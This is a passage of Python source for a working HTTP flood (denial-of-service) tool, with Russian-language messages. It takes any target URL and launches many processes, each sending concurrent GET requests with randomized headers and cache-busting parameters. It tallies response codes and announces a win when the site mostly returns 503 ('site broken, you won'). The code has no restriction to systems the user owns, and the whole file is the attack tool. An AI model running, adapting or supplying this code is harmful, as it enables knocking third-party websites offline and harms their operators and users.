        "Accept-Language": random.choice(ACCEPT_LANGS),
        "Accept-Encoding": "gzip, deflate",
        "Cache-Control": "no-cache",
        "Connection": "close",
    }


def random_url(base, path):
    sep = "&" if "?" in path else "?"
    return f"{base}{path}{sep}r={random.randint(0, 999999)}"


def color_for_code(code: int) -> str:
    if 200 <= code < 300:
        return C.GREEN
    if 300 <= code < 400:
        return C.CYAN
    if 400 <= code < 500:
        return C.YELLOW
    if 500 <= code < 600:
        return C.RED
    return C.WHITE


def worker_process(proc_id, base_url, path, host, stats_queue, stop_event):
    try:
        import aiohttp as _test
    except Exception as e:
        print(f"[worker {proc_id}] НЕТ aiohttp: {e}", flush=True)
        return

    print(f"[worker {proc_id}] старт, цель: {base_url}{path}", flush=True)

    async def one_request(session, url):
        # микро-задержка, чтобы не было лавины одновременных connect()
        await asyncio.sleep(random.uniform(MIN_DELAY, MAX_DELAY))
        try:
            async with session.get(
                url,
                headers=build_headers(host),
                allow_redirects=False,
                timeout=aiohttp.ClientTimeout(total=None, connect=None, sock_read=None),
            ) as resp:
                code = resp.status
                try:
                    await resp.content.read(1)
                except Exception:
                    pass
                stats_queue.put((proc_id, code))
        except aiohttp.ClientConnectorError:
            stats_queue.put((proc_id, -2, "ConnErr"))
        except aiohttp.ClientConnectorSSLError:
            stats_queue.put((proc_id, -3, "SSLErr"))
        except aiohttp.ServerDisconnectedError:
            stats_queue.put((proc_id, -4, "Disconn"))
        except asyncio.TimeoutError:
            stats_queue.put((proc_id, -5, "Timeout"))
        except Exception as e:
            stats_queue.put((proc_id, -1, type(e).__name__))

    async def runner():
        connector = aiohttp.TCPConnector(
            limit=POOL_LIMIT,
            limit_per_host=POOL_LIMIT_PER_HOST,
            ttl_dns_cache=600,
            enable_cleanup_closed=True,
            use_dns_cache=True,
            force_close=True,
            ssl=False,
        )
        async with aiohttp.ClientSession(connector=connector, trust_env=False) as session:
            tasks = []
            for _ in range(WORKERS_PER_PROC):
                tasks.append(asyncio.create_task(one_request(session, random_url(base_url, path))))

            consecutive_errors = 0

            while not stop_event.is_set():
                if not tasks:
                    for _ in range(WORKERS_PER_PROC):
                        tasks.append(asyncio.create_task(one_request(session, random_url(base_url, path))))

                try:
                    done, pending = await asyncio.wait(
                        tasks,
                        return_when=asyncio.FIRST_COMPLETED,
                        timeout=1.0,
                    )
                except RuntimeError:
                    tasks = []
                    continue

                if stop_event.is_set():
                    break

                for _ in done:
                    tasks.append(asyncio.create_task(one_request(session, random_url(base_url, path))))
                tasks = list(pending)

                # если все завершённые — ошибки, сбавляем темп, чтобы ядро освободило сокеты
                if done:
                    err_count = 0
                    for t in done:
                        if t.cancelled():
                            continue
                        exc = t.exception()
                        if exc is not None:
                            err_count += 1
                    if err_count == len(done) and err_count > 0:
                        consecutive_errors += 1
                        if consecutive_errors >= 3:
                            await asyncio.sleep(0.2)
                            consecutive_errors = 0
                    else:
                        consecutive_errors = 0

            for t in tasks:
                t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)

    try:
        asyncio.run(runner())
    except Exception as e:
        print(f"[worker {proc_id}] ошибка: {e}", flush=True)


async def parent(host, ip, port, use_https, path):
    if use_https:
        base_url = f"https://{host}:{port}"
    else:
        base_url = f"http://{ip}:{port}"

    print(f"{C.CYAN}Бью строго по:{C.RESET} {C.WHITE}{base_url}{path}{C.RESET}")

    stats_queue = mp.Queue(maxsize=2_000_000)
    stop_event = mp.Event()

    procs = []
    for i in range(PROCESSES):
        p = mp.Process(target=worker_process, args=(i, base_url, path, host, stats_queue, stop_event))
        p.daemon = True
        p.start()
        procs.append(p)

    sent = 0
    counters = {}
    errors = {}

    end_time = time.monotonic() + DURATION

    print()
    sys.stdout.flush()

    try:
        while time.monotonic() < end_time:
            got_any = False
            while True:
                try:
                    item = stats_queue.get_nowait()
                except Exception:
                    break
                got_any = True
                sent += 1
                if item[1] < 0:
                    err_name = item[2] if len(item) > 2 else "Unknown"
                    errors[err_name] = errors.get(err_name, 0) + 1
                    sys.stdout.write(f"{C.YELLOW}ERR {err_name}{C.RESET}\n")
                else:
                    code = item[1]
                    counters[code] = counters.get(code, 0) + 1
                    color = color_for_code(code)
                    sys.stdout.write(f"{color}{code}{C.RESET}\n")

            if got_any:
                sys.stdout.flush()

            alive = any(p.is_alive() for p in procs)
            if not alive:
                print(f"{C.RED}[!] Все воркеры упали{C.RESET}")
                break

            await asyncio.sleep(0.001)
    except KeyboardInterrupt:
        pass

    stop_event.set()

    deadline = time.monotonic() + 3
    while time.monotonic() < deadline:
        drained = False
        while True:
            try:
                item = stats_queue.get_nowait()
            except Exception:
                break
            drained = True
            sent += 1
            if item[1] < 0:
                err_name = item[2] if len(item) > 2 else "Unknown"
                errors[err_name] = errors.get(err_name, 0) + 1
                sys.stdout.write(f"{C.YELLOW}ERR {err_name}{C.RESET}\n")
            else:
                code = item[1]
                counters[code] = counters.get(code, 0) + 1
                color = color_for_code(code)
                sys.stdout.write(f"{color}{code}{C.RESET}\n")
        if drained:
            sys.stdout.flush()
        else:
            await asyncio.sleep(0.02)

    for p in procs:
        p.join(timeout=1)
        if p.is_alive():
            p.terminate()

    elapsed = time.monotonic() - (end_time - DURATION)

    print()
    print(f"{C.CYAN}{C.BOLD}=== ИТОГ ==={C.RESET}")
    print(f"  {C.YELLOW}Цель:{C.RESET}      {C.WHITE}{base_url}{path}{C.RESET}")
    print(f"  {C.YELLOW}Всего:{C.RESET}     {C.WHITE}{sent}{C.RESET}")
    print(f"  {C.BLUE}Время:{C.RESET}     {C.WHITE}{elapsed:.1f} сек{C.RESET}")
    print(f"  {C.BLUE}Средний RPS:{C.RESET} {C.BLUE}{C.BOLD}{sent/elapsed if elapsed else 0:.0f}{C.RESET}")

    if counters:
        print(f"\n  {C.CYAN}{C.BOLD}--- КОДЫ ---{C.RESET}")
        for code in sorted(counters.keys()):
            color = color_for_code(code)
            pct = counters[code] / sent * 100 if sent else 0
            print(f"  {color}{code}{C.RESET}   {C.WHITE}{counters[code]:>10}{C.RESET}   {color}{pct:>6.1f}%{C.RESET}")

    if errors:
        print(f"\n  {C.CYAN}{C.BOLD}--- ОШИБКИ ---{C.RESET}")
        for name in sorted(errors.keys()):
            pct = errors[name] / sent * 100 if sent else 0
            print(f"  {C.YELLOW}{name}{C.RESET}   {C.WHITE}{errors[name]:>10}{C.RESET}   {C.YELLOW}{pct:>6.1f}%{C.RESET}")

    ok_200 = counters.get(200, 0)
    err_503 = counters.get(503, 0)
    pct_200 = ok_200 / sent * 100 if sent else 0
    pct_503 = err_503 / sent * 100 if sent else 0

    print()
    if pct_503 >= 50:
        print(f"  {C.RED}{C.BOLD}>>> САЙТ СЛОМАН 503 (ТЫ ПОБЕДИЛ) <<<{C.RESET}")
    elif pct_200 >= 90:
        print(f"  {C.GREEN}{C.BOLD}>>> САЙТ РАБОТАЕТ 200 <<<{C.RESET}")
    else:
        print(f"  {C.YELLOW}{C.BOLD}>>> САЙТ НАГРУЖЕН <<<{C.RESET}")


def main():
    banner(PROCESSES)

    raw = input(f"\n{C.CYAN}Введи URL {C.DIM}(например, https://example.com/){C.RESET}: ").strip()
    host, port, use_https, path = parse_url(raw)

    if not host:
        print(f"{C.RED}Не удалось распарсить URL.{C.RESET}")
        return

    print(f"{C.DIM}Из URL определён порт: {port}{C.RESET}")
    port_input = input(
        f"{C.CYAN}Введи порт {C.DIM}[Enter — оставить {port}, или свой: 80, 443, 8080, 8443]{C.RESET}: "
    ).strip()

    if port_input:
        try:
            new_port = int(port_input)
            if new_port < 1 or new_port > 65535:
                print(f"{C.RED}Порт вне диапазона 1-65535, оставляю {port}{C.RESET}")
            else:
                port = new_port
        except ValueError:
            print(f"{C.RED}Не число, оставляю {port}{C.RESET}")

    use_https = port in (443, 8443)

    print(f"{C.DIM}Резолвлю {host} в IPv4...{C.RESET}")
    ip = resolve_ipv4(host)

    print(f"{C.GREEN}IP:{C.RESET} {C.WHITE}{ip}{C.RESET}  "
          f"{C.GREEN}Порт:{C.RESET} {C.WHITE}{port}{C.RESET}  "
          f"{C.GREEN}HTTPS:{C.RESET} {C.WHITE}{use_https}{C.RESET}")
    print(f"{C.DIM}Путь из URL: {path}{C.RESET}")
    print(f"{C.DIM}Бью строго по: {'https' if use_https else 'http'}://{host}:{port}{path}{C.RESET}")
    print(f"{C.DIM}Режим: БЫСТРЫЙ — {DURATION} сек, задержка {MIN_DELAY}-{MAX_DELAY} сек{C.RESET}")

    time.sleep(1)

    try:
        asyncio.run(parent(host, ip, port, use_https, path))
    except KeyboardInterrupt:
        print(f"\n{C.RED}Прервано вручную{C.RESET}")


if __name__ == "__main__":
    main()